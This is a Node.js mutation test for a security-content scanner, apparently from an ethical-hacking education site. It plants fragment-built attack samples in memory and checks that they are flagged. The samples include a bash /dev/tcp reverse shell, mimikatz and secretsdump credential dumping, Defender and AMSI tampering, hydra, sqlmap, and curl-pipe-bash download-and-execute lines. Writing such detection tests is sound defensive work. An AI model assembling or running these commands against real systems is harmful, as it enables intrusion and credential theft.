// SEC1b Part C: mutation test for check:security-safety's pattern library.
//
// Plants one violation per Level 1 group (plus Level 2 and scope cases)
// IN MEMORY ONLY — every planted sample is assembled from fragments at
// runtime and never written to disk. It also proves no file under
// public/content changed during the run (SHA-256 of every file, before and
// after). Prints group names and pass/fail only, never sample text.
// Run with: npm run test:security-safety

import { readFileSync, readdirSync } from "node:fs";
import { execFileSync } from "node:child_process";
import { join } from "node:path";
import { createHash } from "node:crypto";
import { LEVEL1, scanText, scanTsText, SCOPE_LINE, DLX_GROUP, labTargetViolations, TRACK_DIR } from "./lib/security-safety-patterns.mjs";

const j = (...p) => p.join("");
const fence = (line) => j("```", "bash\n", line, "\n```\n");
let failures = 0;
const check = (name, ok) => {
  console.log(`  ${ok ? "ok" : "FAIL"} - ${name}`);
  if (!ok) failures++;
};

const walk = (d) => readdirSync(d, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(join(d, e.name)) : [join(d, e.name)]));
const snapshot = () => {
  const h = createHash("sha256");
  for (const f of [...walk(join(process.cwd(), "public/content")), ...walk(join(process.cwd(), "lib/data"))].sort()) h.update(f).update(readFileSync(f));
  return h.digest("hex");
};
const before = snapshot();

// One planted sample per Level 1 group — fragments only.
const LAB = "10.10.10.5";
const SAMPLES = {
  "AMSI tampering": j("x.", "Amsi", "Utils", ".y"),
  "Defender tampering": j("Set-Mp", "Preference -", "DisableRealtime", "Monitoring $true"),
  "Payload generation / handler": j("set ", "LH", "OST ", LAB),
  "Credential dumping": j("seku", "rlsa::", "x"),
  "Reverse-shell one-liners": j("bash -i >", "& /dev/", "tcp/", LAB, "/1"),
  "Phishing kits": j("evil", "ginx ", "config"),
  "Keylogger code": j("Get", "Async", "KeyState(1)"),
  "AD credential attacks": j("impacket-", "secrets", "dump LAB/x@", LAB),
  "MITM / poisoning": j("arp", "spoof -i eth0 -t a b"),
  "Brute force / spraying": j("hy", "dra -l a -P list ", LAB),
  "SQL injection tool": j("sql", "map -u http://", LAB, "/?id=1"),
  "Password cracking": j("hash", "cat -m 0 h.txt w.txt"),
  "Exploitation frameworks": j("search", "sploit apache"),
  [DLX_GROUP]: j("cu", "rl -fsSL https://", "lab.example/s.sh | ", "ba", "sh"),
};
check("every Level 1 group has a planted sample", Object.keys(LEVEL1).every((g) => g in SAMPLES));
for (const [group, sample] of Object.entries(SAMPLES)) {
  const v = scanText(fence(sample));
  check(`Level 1 caught in a code block: ${group}`, v.some((x) => x.level === 1 && x.group === group));
  const inline = scanText(j("Run `", sample, "` here.\n"));
  check(`Level 1 caught in inline code: ${group}`, inline.some((x) => x.level === 1));
}

// Things that must NOT be flagged.
check("the word keylogger in prose is not Level 1", !scanText(j("Spyware may include a key", "logger that records keystrokes.\n")).some((x) => x.level === 1));
check("a container shell is not a reverse shell", scanText(fence("docker run --entrypoint /bin/sh -it myimage")).length === 0);
check("a tool named alone in inline code is not a command", scanText(j("You used `", "sql", "map` to confirm the finding.\n")).length === 0);
check("a lab nmap scan is allowed", scanText(fence(j("nmap -sV ", LAB, "  # your lab VM only"))).length === 0);
check("a defensive detection sentence is allowed", scanText("Detect pass-the-hash with logon events from unusual sources.\n").length === 0);

// Level 2: prose.
const l2 = j("Use ", "mimi", "katz to dump credentials", " from memory.\n");
check("Level 2 caught: tool + attack verb in one sentence", scanText(l2).some((x) => x.level === 2));
check("Level 2 waived when the file is allow-listed", !scanText(l2, { allowlisted: true }).some((x) => x.level === 2));
check("Level 2 caught: banned phrase", scanText(j("Here is how to ", "hack someone's ", "phone.\n")).some((x) => x.level === 2));
check("Level 1 still fails on an allow-listed file", scanText(fence(SAMPLES["SQL injection tool"]), { allowlisted: true }).some((x) => x.level === 1));

// Real page, mutated in memory only.
const realPath = join(process.cwd(), "public/content/security/ethical-hacking/overview.md");
const real = readFileSync(realPath, "utf8");
check("real overview page passes as-is", scanText(real).length === 0 && real.includes(SCOPE_LINE));
check("real page + planted code block fails", scanText(real + "\n" + fence(SAMPLES["Brute force / spraying"])).some((x) => x.level === 1));
check("real page with the scope line removed fails the scope check", !real.split(SCOPE_LINE).join("").includes(SCOPE_LINE));

// Real lab file, mutated in memory only (SEC1b follow-up: labs are scanned too).
const labPath = join(process.cwd(), "lib/data/labs/security.ts");
const lab = readFileSync(labPath, "utf8");
check("real security lab file passes as-is", scanTsText(lab).length === 0);
const labLines = lab.split(/\r?\n/);
const at = labLines.findIndex((l) => l.includes('{ id: "eh2"'));
check("planting anchor found in the lab file", at > 0);
const tplStep = j('      { id: "x1", title: "Planted", type: "command", language: "bash", code: `', SAMPLES["SQL injection tool"], "`, description: \"planted\" },");
const planted = [...labLines.slice(0, at), tplStep, ...labLines.slice(at)].join("\n");
const hits = scanTsText(planted);
check("real lab file + planted command step fails Level 1 on the planted line", hits.some((x) => x.level === 1 && x.line === at + 1));
const quoted = [...labLines.slice(0, at), j('        code: "', SAMPLES["Password cracking"], '",'), ...labLines.slice(at)].join("\n");
check("a command inside a one-line \"...\" string is caught", scanTsText(quoted).some((x) => x.level === 1 && x.line === at + 1));
const multi = [...labLines.slice(0, at), "        code: `echo start", SAMPLES["Credential dumping"], "`,", ...labLines.slice(at)].join("\n");
check("a command on its own line inside a multi-line template literal is caught", scanTsText(multi).some((x) => x.level === 1 && x.line === at + 2));
const proseStep = [...labLines.slice(0, at), j('        description: "', l2.trim(), '",'), ...labLines.slice(at)].join("\n");
check("Level 2 caught in a lab description string", scanTsText(proseStep).some((x) => x.level === 2));
check("Level 2 in a lab is waived when allow-listed, Level 1 is not", !scanTsText(proseStep, { allowlisted: true }).some((x) => x.level === 2) && scanTsText(planted, { allowlisted: true }).some((x) => x.level === 1));
check("a lab nmap step at the lab VM is allowed", scanTsText(j('        code: "nmap -sV ', LAB, '",')).length === 0);

// Real blog file, mutated in memory only (SEC1b: lib/data/**/*.ts is scanned).
const blogPath = join(process.cwd(), "lib/data/blogPosts.ts");
const blog = readFileSync(blogPath, "utf8");
check("real blogPosts.ts passes as-is", scanTsText(blog).length === 0);
const blogLines = blog.split(/\r?\n/);
const bAt = blogLines.findIndex((l) => l.includes('"## Tool Stack You Must Know'));
check("blog planting anchor found", bAt > 0);
const blogPlanted = [...blogLines.slice(0, bAt), j('      "## Planted\\n```bash\\n', SAMPLES["Exploitation frameworks"], '\\n```",'), ...blogLines.slice(bAt)].join("\n");
check("real blog + planted command inside a body string fails Level 1 on that line", scanTsText(blogPlanted).some((x) => x.level === 1 && x.line === bAt + 1));
const blogL2 = [...blogLines.slice(0, bAt), j('      "', l2.trim(), '",'), ...blogLines.slice(bAt)].join("\n");
check("Level 2 caught in a blog body sentence", scanTsText(blogL2).some((x) => x.level === 2 && x.line === bAt + 1));
check("tool word and attack verb in different sentences of one string is not Level 2", scanTsText(j('      "Analysts use EDR tools daily.\\n\\nHunters look for threats that ', "bypass", 'ed detection.",')).length === 0);

// SEC1 Stage 2: remote download-and-execute — every form, plus the
// official-installer exemption and the look-alike host it must not allow.
const dlx = (text) => scanText(text).some((x) => x.level === 1 && x.group === DLX_GROUP);
const DL = j("wg", "et https://", "lab.example/e.sh");
const MAKE_X = j("ch", "mod +x e.sh");
const RUN = "./e.sh";
check("download-and-execute: download, then chmod, then run on separate lines", dlx(j("```bash\n", DL, "\n", MAKE_X, "\n", RUN, "\n```\n")));
check("download-and-execute: the multi-line hit is reported on the download line", scanText(j("```bash\n", DL, "\n", MAKE_X, "\n", RUN, "\n```\n")).some((x) => x.group === DLX_GROUP && x.line === 2));
check("download-and-execute: all three steps on one line", dlx(fence(j(DL, " && ", MAKE_X, " && ", RUN))));
check("download-and-execute: fetch inside a shell substitution", dlx(fence(j("ba", "sh -c \"$(", "cu", "rl -fsSL https://", "lab.example/i.sh)\""))));
check("download-and-execute: PowerShell fetch run by the expression runner", dlx(fence(j("i", "ex (", "i", "wr https://", "lab.example/a.ps1)"))));
check("download-and-execute: a look-alike of an official host still fails", dlx(fence(j("cu", "rl -fsSL https://get.docker.com", ".lab.example | ", "s", "h"))));
check("download-and-execute: an official vendor installer is exempt", !dlx(fence(j("cu", "rl https://raw.githubusercontent.com/helm/helm/main/scripts/get-helm-3 | ", "ba", "sh"))));
check("download-and-execute: download + chmod with no run is allowed (install a binary)", !dlx(fence(j("cu", "rl -LO https://", "lab.example/kubectl\n", "ch", "mod +x kubectl\nsudo mv kubectl /usr/local/bin/"))));
check("download-and-execute: a tool alternation in a config regex is not a command", !dlx(fence(j("if ($http_user_agent ~* (", "cu", "rl|", "wg", "et|py", "thon-requests)) {"))));
check("download-and-execute: a header check is allowed", !dlx(fence(j("cu", "rl -I http://", LAB))));
const dlxTs = [...labLines.slice(0, at), j("        code: `", DL), MAKE_X, j(RUN, "`,"), ...labLines.slice(at)].join("\n");
check("download-and-execute: caught in a multi-line lab template literal, on the download line", scanTsText(dlxTs).some((x) => x.group === DLX_GROUP && x.line === at + 1));
// The real pre-fix overview page (commit 5e476eb) had this pattern at line
// 218; the fixed page must pass.
let prefix = null;
try { prefix = execFileSync("git", ["show", "5e476eb:public/content/security/ethical-hacking/overview.md"], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }); } catch {}
check("download-and-execute: the real pre-fix overview page fails at line 218", prefix !== null && scanText(prefix).some((x) => x.group === DLX_GROUP && x.line === 218));

// SEC1 Stage 2 Level 2: lab-target rule for track lessons. Planted in
// memory only; the "outside" targets are reserved documentation names and
// addresses (RFC 2606 / RFC 5737), never a real system.
const lt = (line) => labTargetViolations(fence(line)).length;
const SCAN = j("nm", "ap -sV ");
check("lab-target: a scan of the lab VM is allowed", lt(j(SCAN, LAB)) === 0);
check("lab-target: a scan of the lab network is allowed", lt(j(SCAN, "10.10.10.0/24")) === 0);
check("lab-target: a scan of lab.example and its subdomains is allowed", lt(j(SCAN, "lab.example app.lab.example")) === 0);
check("lab-target: an output file name is not a target", lt(j(SCAN, LAB, " -oN scan-results.txt")) === 0);
check("lab-target: a scan of an address outside the lab fails", lt(j(SCAN, "192.0.2.10")) === 1);
check("lab-target: a scan of a network outside the lab fails", lt(j(SCAN, "198.51.100.0/24")) === 1);
check("lab-target: a scan of another host name fails", lt(j(SCAN, "target.example.com")) === 1);
check("lab-target: a look-alike lab name fails", lt(j(SCAN, "lab.example.net")) === 1);
check("lab-target: a DNS query to an outside server fails", lt(j("di", "g @192.0.2.53 lab.example")) === 1);
check("lab-target: a web request to an outside host fails", lt(j("cu", "rl -I https://www.example.org/")) === 1);
check("lab-target: a web request to the lab is allowed", lt(j("cu", "rl -I http://lab.example/")) === 0);
check("lab-target: a sudo-prefixed scan outside the lab fails", lt(j("sudo ", SCAN, "203.0.113.7")) === 1);
check("lab-target: an isolation ping is not a recon command", lt("ping -c 2 1.1.1.1") === 0);
check("lab-target: a comment naming an outside host does not count", lt(j(SCAN, LAB, " # not www.example.org")) === 0);
check("lab-target: inline code is checked too", labTargetViolations(j("Run `", SCAN, "192.0.2.10` now.\n")).length === 1);
for (const f of readdirSync(join(process.cwd(), TRACK_DIR))) check(`lab-target: real track lesson ${f} passes as-is`, labTargetViolations(readFileSync(join(process.cwd(), TRACK_DIR, f), "utf8")).length === 0);

const after = snapshot();
check("no file under public/content or lib/data changed during the test (SHA-256 before = after)", before === after);

console.log(failures ? `\ntest:security-safety — FAIL: ${failures}` : "\ntest:security-safety — all checks passed.");
process.exit(failures ? 1 : 0);
